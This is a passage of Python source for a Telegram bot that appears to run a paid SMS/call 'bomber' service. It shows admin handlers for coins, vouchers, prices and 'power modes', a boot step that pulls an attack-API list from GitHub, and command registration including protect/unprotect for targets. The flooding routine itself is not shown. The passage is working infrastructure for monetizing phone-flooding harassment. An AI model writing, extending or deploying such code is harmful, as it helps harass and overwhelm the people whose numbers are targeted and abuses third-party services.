                await context.bot.send_message(chat_id=target, text=text, parse_mode="HTML")
                sent += 1
                await asyncio.sleep(0.05)
            except Exception:
                failed += 1
        bomber.db.log_activity(uid, "BROADCAST", f"sent={sent} failed={failed}")
        await status_msg.edit_text(f"📣 <b>Broadcast complete</b>\n✅ Sent: {sent}\n❌ Failed: {failed}",
                                   parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_gen_voucher":
        parts = text.strip().split()
        if len(parts) < 2:
            await update.message.reply_text("❌ Use: <code>coins uses [days]</code>", parse_mode="HTML")
            return
        try:
            coins = int(parts[0])
            uses = int(parts[1])
            days = int(parts[2]) if len(parts) > 2 else None
        except ValueError:
            await update.message.reply_text("❌ Invalid numbers.")
            return
        if coins < 1 or uses < 1:
            await update.message.reply_text("❌ Must be positive.")
            return
        expiry = (datetime.now() + timedelta(days=days)).isoformat() if days else None
        code = bomber.db.create_voucher(coins, uses, expiry, uid)
        if not code:
            await update.message.reply_text("❌ Failed to generate code.")
        else:
            exp_str = f"{days} days" if days else "Never"
            await update.message.reply_text(
                f"✅ <b>Voucher Created!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"🎟 <b>Code:</b> <code>{code}</code>\n"
                f"🪙 <b>Coins:</b> {coins}\n"
                f"🎯 <b>Uses:</b> {uses}\n"
                f"📅 <b>Expires:</b> {exp_str}\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"Redeem: <code>/redeem {code}</code>", parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_give_coins":
        parts = text.strip().split()
        if len(parts) < 2:
            await update.message.reply_text("❌ Use: <code>&lt;user_id&gt; &lt;amount&gt;</code>", parse_mode="HTML")
            return
        try:
            tid = int(parts[0])
            amount = int(parts[1])
        except ValueError:
            await update.message.reply_text("❌ Invalid numbers.")
            return
        if amount < 1:
            await update.message.reply_text("❌ Amount must be positive.")
            return
        new_bal = bomber.db.add_coins(tid, amount, "coin_add")
        await update.message.reply_text(
            f"🪙 Gave <b>{amount} coins</b> to <code>{tid}</code>.\nNew balance: <b>{new_bal}</b>",
            parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_price_edit":
        key = state.get("key")
        val = text.strip()
        if not val or not key:
            await update.message.reply_text("❌ Empty price.")
            return
        bomber.db.set_setting(f"price_{key}", val)
        await update.message.reply_text(
            f"✅ Updated <b>{key}</b> to <b>{val}</b>.", parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_maint_msg":
        bomber.db.set_setting("maintenance_msg", text)
        await update.message.reply_text("✅ Maintenance message updated.", parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    elif step == "admin_edit_powers":
        target = state.get("target")
        powers = [p.strip() for p in re.split(r"[,\s]+", text) if p.strip() in POWER_MODES]
        if not powers:
            await update.message.reply_text("❌ No valid power modes. Use: 100,200,300")
            return
        if not target:
            await update.message.reply_text("❌ Missing target.")
            bomber.user_states.pop(uid, None)
            return
        bomber.db.set_user_powers(target, powers)
        await update.message.reply_text(
            f"⚡ Set powers for <code>{target}</code>: <b>{', '.join(powers)}%</b>",
            parse_mode="HTML")
        bomber.user_states.pop(uid, None)

    else:
        # Unknown admin step — clear it
        bomber.user_states.pop(uid, None)


# ==========================================
# 🚀 MAIN ENTRY POINT
# ==========================================
async def post_init(application):
    """Runs after the bot initializes, before polling starts."""
    try:
        await _pull_api_file_from_github()
    except Exception as e:
        logger.warning(f"API file pull on boot failed: {e}")
    try:
        migrated = bomber._migrate_apis_if_needed()
        if migrated:
            logger.info(f"Migrated {migrated} legacy APIs")
    except Exception as e:
        logger.warning(f"API migration on boot failed: {e}")
    bomber.load_apis()
    logger.info(f"✅ Bot ready. Enabled APIs: {len(ALL_APIS)}")


def main():
    # === Python 3.12 + PTB < 20.7 workaround ===
    # PTB's Application.run_polling() internally calls asyncio.get_event_loop(),
    # which on Python 3.12 raises:
    #   RuntimeError: There is no current event loop in thread 'MainThread'
    # if no loop is set on the current thread. Ensure one exists (and is open)
    # before run_polling() is invoked.
    try:
        _loop = asyncio.get_event_loop()
        if _loop.is_closed():
            raise RuntimeError("event loop is closed")
    except RuntimeError:
        asyncio.set_event_loop(asyncio.new_event_loop())
    # === END WORKAROUND ===

    if not BOT_TOKEN:
        raise SystemExit("❌ BOT_TOKEN is missing in environment / .env")
    if not ADMIN_ID:
        raise SystemExit("❌ ADMIN_ID is missing in environment / .env")

    application = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(post_init)
        .build()
    )

    # ---- Commands ----
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("stop", stop_command))
    application.add_handler(CommandHandler("redeem", redeem_cmd))
    application.add_handler(CommandHandler("wallet", wallet_cmd))
    application.add_handler(CommandHandler("ping", ping_cmd))

    # ---- Admin commands ----
    application.add_handler(CommandHandler("admin", open_admin_panel))
    application.add_handler(CommandHandler("backup", backup_cmd))
    application.add_handler(CommandHandler("dbinfo", dbinfo_cmd))
    application.add_handler(CommandHandler("protect", protect_cmd))
    application.add_handler(CommandHandler("unprotect", unprotect_cmd))
    application.add_handler(CommandHandler("protected", protected_list_cmd))
    application.add_handler(CommandHandler("grant", grant_vip_cmd))
    application.add_handler(CommandHandler("revoke", revoke_vip_cmd))
    application.add_handler(CommandHandler("ban", ban_cmd))
    application.add_handler(CommandHandler("unban", unban_cmd))
    application.add_handler(CommandHandler("addchannel", add_channel_cmd))
    application.add_handler(CommandHandler("remchannel", remove_channel_cmd))
    application.add_handler(CommandHandler("logs", logs_cmd))
    application.add_handler(CommandHandler("genvoucher", gen_voucher_cmd))
    application.add_handler(CommandHandler("delvoucher", del_voucher_cmd))
    application.add_handler(CommandHandler("givecoins", give_coins_cmd))
    application.add_handler(CommandHandler("maint", maint_cmd))
    application.add_handler(CommandHandler("downloaddb", download_db_cmd))
    application.add_handler(CommandHandler("setprice", setprice_cmd))
    application.add_handler(CommandHandler("setpowers", setpowers_cmd))

    # ---- Callback query handler ----
    application.add_handler(CallbackQueryHandler(handle_callback))

    # ---- Document handler for apis.txt upload ----
    application.add_handler(MessageHandler(filters.Document.ALL, handle_api_document))

    # ---- Text handler (last) — reply keyboard + state machine ----
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))

    logger.info("🚀 Starting Stallion Premium Bot…")
    application.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()